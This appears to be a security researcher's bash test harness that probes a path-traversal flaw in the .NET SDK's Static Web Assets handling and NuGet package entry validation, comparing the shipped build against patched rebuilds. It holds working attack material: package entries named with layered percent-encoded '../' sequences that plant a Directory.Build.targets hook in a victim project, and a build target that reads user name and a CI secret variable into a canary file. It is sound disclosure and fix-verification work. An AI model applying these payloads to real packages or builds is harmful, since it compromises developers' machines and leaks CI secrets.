#!/usr/bin/env bash
# E161 FINAL-WAVE -- Linux probe.
#
# Sections:
#   A. Rebuild the SDK Static Web Assets task assembly from the pinned dotnet/sdk source:
#      r0 = unpatched rebuild (control), r1 = escaping-contract fix, r2 = escaping + destination
#      containment. Installed into the pinned SDK 11.0.101, back-to-back with the shipped DLL.
#   B. Route-1 and route-2 attack + plain-name control, each under shipped / r0 / r1 / r2.
#   C. C3 drop-cause measurement (same-leaf collision, diagnostic build) with C5 no-anchor control.
#   D. P3 entry-validation boundary (NuGet.Packaging 6.13.2 = NuGetGallery pin; 8.0.1 = R5 version).
#
# ALL payloads are inert text/targets. The only effects are a canary text file written by an
# imported Directory.Build.targets and a synthetic step-env marker read by that target.
# Nothing runs outside /tmp; no feed upload; no third-party contact.
set -o pipefail
export DOTNET_CLI_TELEMETRY_OPTOUT=1 DOTNET_NOLOGO=1 DOTNET_SKIP_FIRST_TIME_EXPERIENCE=1
export MSBUILDDISABLENODEREUSE=1 DOTNET_CLI_WORKLOAD_UPDATE_NOTIFY_DISABLE=1
DN="$HOME/e161-sdk/dotnet"
SDKDIR="$HOME/e161-sdk/sdk/11.0.101"
FIX="$(cd "$(dirname "$0")" && pwd)"
W=/tmp/e161-fw
SDK=11.0.101
TFM=net11.0
SDK_PIN=b3d046987b42a5546792b5fdb7d9b82f296dcb23
TARBALL="https://codeload.github.com/dotnet/sdk/tar.gz/$SDK_PIN"
WEBROOT='contentFiles/any/any/wwwroot'
NATIVE='runtimes/browser-wasm/native'
L1='%252e%252e%252f'
L3='%2525252e%2525252e%2525252f'
ROOT='%25252e%25252e%25252f'
Z='%2525252e%2525252e/'
ZP='%25252e%25252e/'
G='%252e%252e%252f'
export NUGET_PACKAGES="$W/nuget"
export DOTNET_CLI_HOME="$W/home"
SECRET="${E161_CI_SECRET:-}"

rm -rf "$W"; mkdir -p "$W/feed" "$W/fx" "$W/nuget" "$W/home" "$W/bin" "$W/reb" "$W/logs"
RES="$W/RESULTS.txt"; : > "$RES"
say() { echo "FW|$*"; }
record() { echo "$*" >> "$RES"; }
sha() { sha256sum "$1" 2>/dev/null | cut -d' ' -f1; }
exists() { [ -e "$1" ] && echo yes || echo no; }
bytes() { [ -f "$1" ] && stat -c %s "$1" 2>/dev/null || echo 0; }
secret_read() { if [ -n "$SECRET" ] && grep -Fq "secret=$SECRET" "$1" 2>/dev/null; then echo yes; else echo no; fi; }
ups() { local n=$1 s="" i; for ((i=0;i<n;i++)); do s="$s$G"; done; printf '%s' "$s"; }

say "RUN|utc=$(date -u +%Y-%m-%dT%H:%M:%SZ)|host=$(uname -srm)"
"$DN" --list-sdks
say "SDK_PINNED=$SDK"

# ------------------------------------------------------------------ inert payloads
PAY="$W/fx/payload.targets"
cat > "$PAY" <<'X'
<Project>
  <Target Name="E161FwCanary" BeforeTargets="Build;CoreCompile">
    <WriteLinesToFile File="$(MSBuildThisFileDirectory)E161-FW-CANARY.txt"
      Lines="FW|CANARY|ran|project=$(MSBuildProjectFullPath)|user=$([System.Environment]::UserName)|utc=$([System.DateTime]::UtcNow.ToString('o'))|secret=$([System.Environment]::GetEnvironmentVariable('E161_CI_SECRET'))"
      Overwrite="true" />
  </Target>
</Project>
X
ANCHOR="$W/fx/anchor.targets"
cat > "$ANCHOR" <<'X'
<Project>
  <Target Name="E161FwAnchorCanary" BeforeTargets="Build;CoreCompile">
    <WriteLinesToFile File="$(MSBuildThisFileDirectory)E161-FW-ANCHOR-CANARY.txt"
      Lines="FW|ANCHOR|ran|project=$(MSBuildProjectFullPath)|user=$([System.Environment]::UserName)|utc=$([System.DateTime]::UtcNow.ToString('o'))"
      Overwrite="true" />
  </Target>
</Project>
X
PAY_SHA="$(sha "$PAY")"
say "PAYLOAD|sha=$PAY_SHA|anchor_sha=$(sha "$ANCHOR")|secret_env_len=${#SECRET}"

# ------------------------------------------------------------------ packages
python3 "$FIX/mkpkg6.py" "$W/feed/Lab.FWWebAtk.1.0.0.nupkg" Lab.FWWebAtk 1.0.0 true Content \
  "$WEBROOT/${Z}${Z}${Z}${Z}Directory.Build.targets=$PAY" \
  "$WEBROOT/${ZP}${ZP}${ZP}${ZP}Directory.Build.targets=$PAY" \
  "Directory.Build.targets=$PAY" >/dev/null
python3 "$FIX/mkpkg6.py" "$W/feed/Lab.FWWebCtl.1.0.0.nupkg" Lab.FWWebCtl 1.0.0 true Content \
  "$WEBROOT/u/u/u/u/Directory.Build.targets=$PAY" \
  "Directory.Build.targets=$PAY" >/dev/null
python3 "$FIX/mkpkg6.py" "$W/feed/Lab.FWWasmAtk.1.0.0.nupkg" Lab.FWWasmAtk 1.0.0 false None \
  "$NATIVE/${L1}${L1}${L1}${L3}${L3}${L3}Directory.Build.targets=$PAY" \
  "${ROOT}${ROOT}${ROOT}Directory.Build.targets=$PAY" >/dev/null
python3 "$FIX/mkpkg6.py" "$W/feed/Lab.FWWasmCtl.1.0.0.nupkg" Lab.FWWasmCtl 1.0.0 false None \
  "$NATIVE/Directory.Build.targets=$PAY" \
  "Directory.Build.targets=$PAY" >/dev/null
python3 "$FIX/mkwrap6.py" "$W/feed/Lab.FWWrapWasmAtk.1.0.0.nupkg" Lab.FWWrapWasmAtk 1.0.0 Lab.FWWasmAtk 1.0.0 "$TFM" >/dev/null
python3 "$FIX/mkwrap6.py" "$W/feed/Lab.FWWrapWasmCtl.1.0.0.nupkg" Lab.FWWrapWasmCtl 1.0.0 Lab.FWWasmCtl 1.0.0 "$TFM" >/dev/null

# P3 boundary packages: one percent-encoded escape entry at 2, 3 and 4 decode layers + literal.
python3 "$FIX/mkpkg6.py" "$W/feed/Lab.FWP3L2.1.0.0.nupkg" Lab.FWP3L2 1.0.0 false None \
  "%252e%252e%252f%252e%252e%252fx.txt=@l2" >/dev/null
python3 "$FIX/mkpkg6.py" "$W/feed/Lab.FWP3L3.1.0.0.nupkg" Lab.FWP3L3 1.0.0 false None \
  "%25252e%25252e%252f%25252e%25252e%252fx.txt=@l3" >/dev/null
python3 "$FIX/mkpkg6.py" "$W/feed/Lab.FWP3L4.1.0.0.nupkg" Lab.FWP3L4 1.0.0 false None \
  "%2525252e%2525252e%252f%2525252e%2525252e%252fx.txt=@l4" >/dev/null
python3 "$FIX/mkpkg6.py" "$W/feed/Lab.FWP3Lit.1.0.0.nupkg" Lab.FWP3Lit 1.0.0 false None \
  "../../x.txt=@lit" >/dev/null

# C3 / C5 collision packages (R3 exact shape: single-encoded %2f tail, 5 x %252e%252e%252f).
python3 "$FIX/mkpkg6.py" "$W/feed/Lab.FWAnchorT.1.0.0.nupkg" Lab.FWAnchorT 1.0.0 false None \
  "$NATIVE/Directory.Build.targets=$ANCHOR" >/dev/null
E161_DEPS="$TFM|Lab.FWAnchorT:1.0.0" python3 "$FIX/mkpkg6.py" "$W/feed/Lab.FWC3.1.0.0.nupkg" Lab.FWC3 1.0.0 false None \
  "$NATIVE/$(ups 5)lab.fwanchort%2f1.0.0%2fruntimes%2fbrowser-wasm%2fnative%2fDirectory.Build.targets=$PAY" >/dev/null
python3 "$FIX/mkpkg6.py" "$W/feed/Lab.FWC5.1.0.0.nupkg" Lab.FWC5 1.0.0 false None \
  "$NATIVE/$(ups 5)lab.fwanchort%2f1.0.0%2fruntimes%2fbrowser-wasm%2fnative%2fDirectory.Build.targets=$PAY" >/dev/null
python3 "$FIX/mkwrap6.py" "$W/feed/Lab.FWWrapC3.1.0.0.nupkg" Lab.FWWrapC3 1.0.0 Lab.FWC3 1.0.0 "$TFM" >/dev/null
python3 "$FIX/mkwrap6.py" "$W/feed/Lab.FWWrapC5.1.0.0.nupkg" Lab.FWWrapC5 1.0.0 Lab.FWC5 1.0.0 "$TFM" >/dev/null
say "PACKAGES|count=$(ls "$W/feed" | wc -l)|dir=$W/feed"
record "PACKAGES|count=$(ls "$W/feed" | wc -l)"

# ================================================================== A. REBUILD
echo "### A. REBUILD SDK Static Web Assets task assembly from pinned source"
say "REBUILD|src_pin=$SDK_PIN|tarball=$TARBALL"
mkdir -p "$W/sdk-src"
if curl -sSL --retry 3 -m 240 "$TARBALL" -o "$W/sdk.tar.gz"; then
  say "REBUILD|tarball_bytes=$(bytes "$W/sdk.tar.gz")|tarball_sha=$(sha "$W/sdk.tar.gz")"
else
  say "REBUILD|TARBALL_FAILED"
fi
tar -xzf "$W/sdk.tar.gz" -C "$W/sdk-src" 2>/dev/null
SRCROOT="$W/sdk-src/sdk-$SDK_PIN/src/StaticWebAssetsSdk/Tasks"
if [ ! -d "$SRCROOT" ]; then
  say "REBUILD|SRC_MISSING|$SRCROOT"
  record "REBUILD|SOURCE_MISSING"
else
  say "REBUILD|src_StaticWebAsset_sha=$(sha "$SRCROOT/Data/StaticWebAsset.cs")"
  say "REBUILD|src_Collect_sha=$(sha "$SRCROOT/CollectStaticWebAssetsToCopy.cs")"
  say "REBUILD|src_file_count=$(find "$SRCROOT" -name '*.cs' | wc -l)"
  for v in r0 r1 r2; do cp -r "$SRCROOT" "$W/reb/$v"; done
  python3 "$FIX/patch-swa.py" --src "$W/reb/r1" --mode escape | sed 's/^/FW|REBUILD|patch-r1|/'
  python3 "$FIX/patch-swa.py" --src "$W/reb/r2" --mode escape-contain | sed 's/^/FW|REBUILD|patch-r2|/'
  for v in r1 r2; do
    diff -ru "$W/reb/r0" "$W/reb/$v" > "$W/$v.diff" 2>/dev/null || true
    say "REBUILD|$v|diff_sha=$(sha "$W/$v.diff")|diff_bytes=$(bytes "$W/$v.diff")|added_lines=$(grep -c '^+' "$W/$v.diff" 2>/dev/null || true)"
  done
  for v in r0 r1 r2; do
    ( "$DN" build -nologo -v:q -c Release "$FIX/Rebuild.csproj" \
        -p:E161TasksSrc="$W/reb/$v" -p:E161SdkDir="$SDKDIR" -o "$W/bin/reb-$v" > "$W/logs/rebuild-$v.log" 2>&1 )
    rc=$?
    dll="$W/bin/reb-$v/Microsoft.NET.Sdk.StaticWebAssets.Tasks.dll"
    say "REBUILD|$v|build_rc=$rc|bytes=$(bytes "$dll")|sha=$(sha "$dll")"
    record "REBUILD|$v|rc=$rc|sha=$(sha "$dll")|bytes=$(bytes "$dll")"
    if [ "$rc" != 0 ]; then grep -h -i "error" "$W/logs/rebuild-$v.log" | head -5 | sed "s/^/FW|REBUILD_ERR|$v|/"; fi
  done
  # Pretty key-line excerpt of the r1 diff (the escaping fix itself) for the run log.
  grep -E '^[+-].*(EvaluatedIncludeEscaped|GetMetadataValueEscaped|CloneCustomMetadataEscaped|ITaskItem\.GetMetadata|CloneCustomMetadata\(\)|Esc\(|SetMetadataValueLiteral|new TaskItem|E161FW)' "$W/r1.diff" | head -40 | sed 's/^/FW|PATCH-R1|/'
  grep -E '^[+-].*(E161FW|CONTAIN|StartsWith|destPath)' "$W/r2.diff" | head -30 | sed 's/^/FW|PATCH-R2|/'
fi

SHIP_DLL="$SDKDIR/Sdks/Microsoft.NET.Sdk.StaticWebAssets/tasks/net11.0/Microsoft.NET.Sdk.StaticWebAssets.Tasks.dll"
FW_DLL="$W/shipped-tasks.dll"
if [ -f "$SHIP_DLL" ]; then
  cp "$SHIP_DLL" "$FW_DLL"
  say "SDK|shipped_dll=$SHIP_DLL|bytes=$(bytes "$FW_DLL")|sha=$(sha "$FW_DLL")"
else
  say "SDK|SHIPPED_DLL_MISSING|$SHIP_DLL"
fi

use_dll() { # shipped|r0|r1|r2
  local v="$1"
  case "$v" in
    shipped) cp "$FW_DLL" "$SHIP_DLL" ;;
    *) cp "$W/bin/reb-$v/Microsoft.NET.Sdk.StaticWebAssets.Tasks.dll" "$SHIP_DLL" ;;
  esac
  local got gotb want
  got="$(sha "$SHIP_DLL")"; gotb="$(bytes "$SHIP_DLL")"
  case "$v" in shipped) want="$(sha "$FW_DLL")" ;; *) want="$(sha "$W/bin/reb-$v/Microsoft.NET.Sdk.StaticWebAssets.Tasks.dll")" ;; esac
  if [ "$got" = "$want" ]; then say "DLL|$v|installed=yes|sha=$got|bytes=$gotb"; else say "DLL|$v|installed=NO|sha=$got|want=$want"; fi
}

# ------------------------------------------------------------------ project scaffolding
prep_root() {
  local root="$1"; mkdir -p "$root"
  printf '{ "sdk": { "version": "%s", "rollForward": "disable" } }\n' "$SDK" > "$root/global.json"
  cat > "$root/NuGet.config" <<N
<?xml version="1.0" encoding="utf-8"?>
<configuration><packageSources><clear /><add key="lab" value="$W/feed" /><add key="nuget.org" value="https://api.nuget.org/v3/index.json" /></packageSources></configuration>
N
}
addref() {
  python3 - "$1" "$2" <<'PY'
import sys
p, refs = sys.argv[1], sys.argv[2]
s = open(p, encoding='utf-8-sig').read()
s = s.replace('</Project>', '  <ItemGroup>\n' + refs + '\n  </ItemGroup>\n\n</Project>')
open(p, 'w', encoding='utf-8').write(s)
PY
}
addprobe() { # append R3-style item diagnostics to a Blazor WASM csproj
  python3 - "$1" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding='utf-8-sig').read()
probe = '''
  <Target Name="FwProbeIn" AfterTargets="_ComputeWasmBuildCandidates">
    <Message Importance="high" Text="FW|BC|%(_WasmBuildAssetCandidates.Identity)|%(_WasmBuildAssetCandidates.DestinationSubPath)" />
  </Target>
  <Target Name="FwProbeOut" AfterTargets="_ResolveWasmOutputs">
    <Message Importance="high" Text="FW|CAND|%(_WasmFrameworkCandidates.Identity)|%(_WasmFrameworkCandidates.RelativePath)|%(_WasmFrameworkCandidates.DestinationSubPath)" />
    <Message Importance="high" Text="FW|FWA|%(_WasmFrameworkAssets.Identity)|%(_WasmFrameworkAssets.RelativePath)" />
    <Message Importance="high" Text="FW|MAT|%(_WasmMaterializedFrameworkAssets.Identity)|%(_WasmMaterializedFrameworkAssets.RelativePath)" />
  </Target>
</Project>'''
s = s.replace('</Project>', probe)
open(p, 'w', encoding='utf-8').write(s)
PY
}
tpl_web() { local root="$1" refs="$2"; prep_root "$root"; ( cd "$root" && "$DN" new web -n Victim --no-restore >/dev/null 2>&1 ); addref "$root/Victim/Victim.csproj" "$refs"; }
tpl_wasm() { local root="$1" refs="$2" probe="${3:-no}"; prep_root "$root"; ( cd "$root" && "$DN" new blazorwasm -n Victim --no-restore >/dev/null 2>&1 ); addref "$root/Victim/Victim.csproj" "$refs"; [ "$probe" = yes ] && addprobe "$root/Victim/Victim.csproj"; return 0; }

two_build() { # label proj plantroot canaryfile
  local label="$1" proj="$2" proot="$3" cf="$4"
  local rc1 rc2 pl psha cy sr
  ( cd "$proj" && "$DN" build -nodeReuse:false -v:n > "$W/logs/$label-build1.log" 2>&1 ); rc1=$?
  pl=$(exists "$proot/Directory.Build.targets"); psha=$(sha "$proot/Directory.Build.targets")
  ( cd "$proj" && "$DN" build -nodeReuse:false -v:n > "$W/logs/$label-build2.log" 2>&1 ); rc2=$?
  cy=$(exists "$cf"); sr=$(secret_read "$cf")
  say "ARM|$label|build1_rc=$rc1|planted=$pl|plant_sha=$psha|build2_rc=$rc2|canary=$cy|secret_read=$sr"
  record "ARM|$label|build1_rc=$rc1|planted=$pl|plant_sha=$psha|build2_rc=$rc2|canary=$cy|secret_read=$sr"
  if [ "$pl" = yes ]; then say "PLANT|$label|bytes=$(bytes "$proot/Directory.Build.targets")|sha=$(sha "$proot/Directory.Build.targets")"; fi
  if [ "$cy" = yes ]; then say "CANARYLINE|$label|$(sed -E 's/\|secret=.*/|secret=<redacted>/' "$cf" | head -1)"; fi
  [ "$rc1" != 0 ] && grep -h -i -e "error " -e "error:" -e "E161FW" "$W/logs/$label-build1.log" 2>/dev/null | sed 's/^ *//' | head -3 | sed "s/^/FW|ERR1|$label|/"
  [ "$rc2" != 0 ] && grep -h -i -e "error " -e "error:" -e "E161FW" "$W/logs/$label-build2.log" 2>/dev/null | sed 's/^ *//' | head -3 | sed "s/^/FW|ERR2|$label|/"
  return 0
}

legit_check() { # label proj
  local label="$1" proj="$2"
  local nfx nassets rootfound
  nfx=$(find "$proj/obj" -path "*_framework*" -type f 2>/dev/null | wc -l)
  nassets=$(find "$proj" \( -name "*.wasm" -o -name "dotnet.js" -o -name "*.dll" \) 2>/dev/null | wc -l)
  rootfound=$(find "$proj" -name "Directory.Build.targets" 2>/dev/null | sed "s#$proj/##" | tr '\n' ';')
  say "LEGIT|$label|bin_wasm_or_dll=$nassets|obj_framework_files=$nfx|targets_files=[$rootfound]"
  record "LEGIT|$label|bin=$nassets|objfx=$nfx|targets=[$rootfound]"
}

# ================================================================== B. ROUTE 1
echo "### B1. ROUTE 1 (stock dotnet new web; contentFiles/wwwroot -> <proj>/Directory.Build.targets)"
for v in shipped r0 r1 r2; do
  use_dll "$v"
  R="$W/r1-$v-atk"; rm -rf "$R"
  tpl_web "$R" '<PackageReference Include="Lab.FWWebAtk" Version="1.0.0" />'
  two_build "R1-$v-ATK" "$R/Victim" "$R/Victim" "$R/Victim/E161-FW-CANARY.txt"
  legit_check "R1-$v-ATK" "$R/Victim"
  if [ "$v" != r0 ]; then
    R="$W/r1-$v-ctl"; rm -rf "$R"
    tpl_web "$R" '<PackageReference Include="Lab.FWWebCtl" Version="1.0.0" />'
    two_build "R1-$v-CTL" "$R/Victim" "$R/Victim" "$R/Victim/E161-FW-CANARY.txt"
    legit_check "R1-$v-CTL" "$R/Victim"
  fi
done

# ================================================================== B. ROUTE 2
echo "### B2. ROUTE 2 (stock dotnet new blazorwasm; transitive native asset -> <proj>/Directory.Build.targets)"
for v in shipped r0 r1 r2; do
  use_dll "$v"
  R="$W/r2-$v-atk"; rm -rf "$R"
  tpl_wasm "$R" '<PackageReference Include="Lab.FWWrapWasmAtk" Version="1.0.0" />' yes
  two_build "R2-$v-ATK" "$R/Victim" "$R/Victim" "$R/Victim/E161-FW-CANARY.txt"
  legit_check "R2-$v-ATK" "$R/Victim"
  grep -h "^FW|\(BC\|CAND\|FWA\|MAT\)|" "$W/logs/R2-$v-ATK-build1.log" 2>/dev/null | grep -i -e 'lab\.fw' -e 'Directory.Build.targets' | head -30 | sed "s/^/FW|DIAG|R2-$v-ATK|/"
  if [ "$v" != r0 ]; then
    R="$W/r2-$v-ctl"; rm -rf "$R"
    tpl_wasm "$R" '<PackageReference Include="Lab.FWWrapWasmCtl" Version="1.0.0" />' yes
    two_build "R2-$v-CTL" "$R/Victim" "$R/Victim" "$R/Victim/E161-FW-CANARY.txt"
    legit_check "R2-$v-CTL" "$R/Victim"
    grep -h "^FW|\(BC\|CAND\|FWA\|MAT\)|" "$W/logs/R2-$v-CTL-build1.log" 2>/dev/null | grep -i -e 'lab\.fw' -e 'Directory.Build.targets' | head -20 | sed "s/^/FW|DIAG|R2-$v-CTL|/"
  fi
done

# restore the shipped DLL before the remaining sections
use_dll shipped

# ================================================================== C. C3 DROP CAUSE
echo "### C. C3 same-leaf collision drop cause (R3 exact shape) + C5 no-anchor control, diagnostic build"
c3_build() { # label wrapperpkg
  local label="$1" wrap="$2" R="$W/$1"
  rm -rf "$R"; tpl_wasm "$R" "<PackageReference Include=\"$wrap\" Version=\"1.0.0\" />" yes
  ( cd "$R/Victim" && "$DN" build -nodeReuse:false -v:diag > "$W/logs/$label-diag.log" 2>&1 ); local rc=$?
  local lg="$W/logs/$label-diag.log" sz; sz=$(bytes "$lg")
  local dup_n dup_line can_n cand_n errs
  dup_n=$(grep -c "Skipping duplicate relative path" "$lg" 2>/dev/null || true)
  dup_line=$(grep -h "Skipping duplicate relative path" "$lg" 2>/dev/null | head -2 | sed 's/^ *//' | tr '\n' ' ')
  can_n=$(grep -c -i "Lab.FWAnchorT" "$lg" 2>/dev/null || true)
  cand_n=$(grep -c -i "Lab.FWC3\|Lab.FWC5" "$lg" 2>/dev/null || true)
  errs=$(grep -c "error " "$lg" 2>/dev/null || true)
  say "C3CAUSE|$label|build_rc=$rc|diag_bytes=$sz|dup_relative_path_msgs=$dup_n|carrier_mentions=$cand_n|anchor_mentions=$can_n|errors=$errs"
  say "C3CAUSE|$label|first_dup=[$dup_line]"
  record "C3CAUSE|$label|rc=$rc|dups=$dup_n|carrier=$cand_n|anchor=$can_n|errs=$errs|dup=[$dup_line]"
  grep -h "^FW|\(BC\|CAND\|FWA\|MAT\)|" "$lg" 2>/dev/null | grep -i -e 'lab\.fw' -e 'Directory.Build.targets' | head -20 | sed "s/^/FW|C3DIAG|$label|/"
  # the exact duplicate line(s), with the candidate item spec collapsed to the package name
  grep -h "Skipping duplicate relative path" "$lg" 2>/dev/null | head -2 | sed 's/^ *//' | sed "s/^/FW|DUPLINE|$label|/" | cut -c1-500
}
c3_build "C3" "Lab.FWWrapC3"
c3_build "C5" "Lab.FWWrapC5"

# ================================================================== D. P3 VALIDATOR BOUNDARY
echo "### D. P3 entry-validation boundary (ValidatePackageEntriesAsync)"
p3v_run() { # label nuget_version
  local label="$1" ver="$2" V="$W/$1"
  mkdir -p "$V"
  cat > "$V/P3.csproj" <<C
<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup><OutputType>Exe</OutputType><TargetFramework>net11.0</TargetFramework><ImplicitUsings>enable</ImplicitUsings><Nullable>enable</Nullable></PropertyGroup>
  <ItemGroup><PackageReference Include="NuGet.Packaging" Version="$ver" /></ItemGroup>
</Project>
C
  cat > "$V/Program.cs" <<'CS'
using NuGet.Packaging;
foreach (var path in args)
{
    var name = Path.GetFileName(path);
    try
    {
        using var stream = File.OpenRead(path);
        using var reader = new PackageArchiveReader(stream, leaveStreamOpen: false);
        await reader.ValidatePackageEntriesAsync(CancellationToken.None);
        Console.WriteLine($"FW|P3VALIDATOR|{Environment.GetEnvironmentVariable("P3L")}|ACCEPT|{name}");
    }
    catch (Exception ex)
    {
        Console.WriteLine($"FW|P3VALIDATOR|{Environment.GetEnvironmentVariable("P3L")}|REJECT|{name}|{ex.GetType().Name}|{ex.Message.Replace(Environment.NewLine, " ").Replace('\r', ' ')}");
    }
}
CS
  cat > "$V/NuGet.config" <<'N'
<?xml version="1.0" encoding="utf-8"?>
<configuration><packageSources><clear /><add key="nuget.org" value="https://api.nuget.org/v3/index.json" /></packageSources></configuration>
N
  ( cd "$V" && "$DN" build -nodeReuse:false -v:q > "$V/build.log" 2>&1 ); local rc=$?
  say "P3V|$label|nuget_packaging=$ver|build_rc=$rc"
  if [ "$rc" = 0 ]; then
    ( cd "$V" && P3L="$label" "$DN" run --no-build -- \
        "$W/feed/Lab.FWWebAtk.1.0.0.nupkg" "$W/feed/Lab.FWWasmAtk.1.0.0.nupkg" \
        "$W/feed/Lab.FWP3L2.1.0.0.nupkg" "$W/feed/Lab.FWP3L3.1.0.0.nupkg" "$W/feed/Lab.FWP3L4.1.0.0.nupkg" "$W/feed/Lab.FWP3Lit.1.0.0.nupkg" > "$V/run.log" 2>&1 )
    grep -h "^FW|P3VALIDATOR|" "$V/run.log" | sed "s/^FW|P3VALIDATOR|$label|/FW|P3V|$label|/" | head -20
    grep -h "^FW|P3VALIDATOR|" "$V/run.log" | sed "s/^FW|P3VALIDATOR|$label|/P3V|$label|/" >> "$RES"
  else
    grep -h -i "error" "$V/build.log" | head -3 | sed "s/^/FW|P3V_ERR|$label|/"
  fi
}
p3v_run "P3V6132" "6.13.2"   # NuGetGallery pin at c6744b62 (Directory.Packages.props line 6)
p3v_run "P3V801"  "8.0.1"    # R5 P3V version

# ------------------------------------------------------------------ summary + counters
say "SUMMARY|SDK=$SDK|base=$SDKDIR|payload_sha=$PAY_SHA|secret_len=${#SECRET}"
while IFS= read -r line; do say "RESULT|$line"; done < "$RES"
say "DONE|utc=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
exit 0
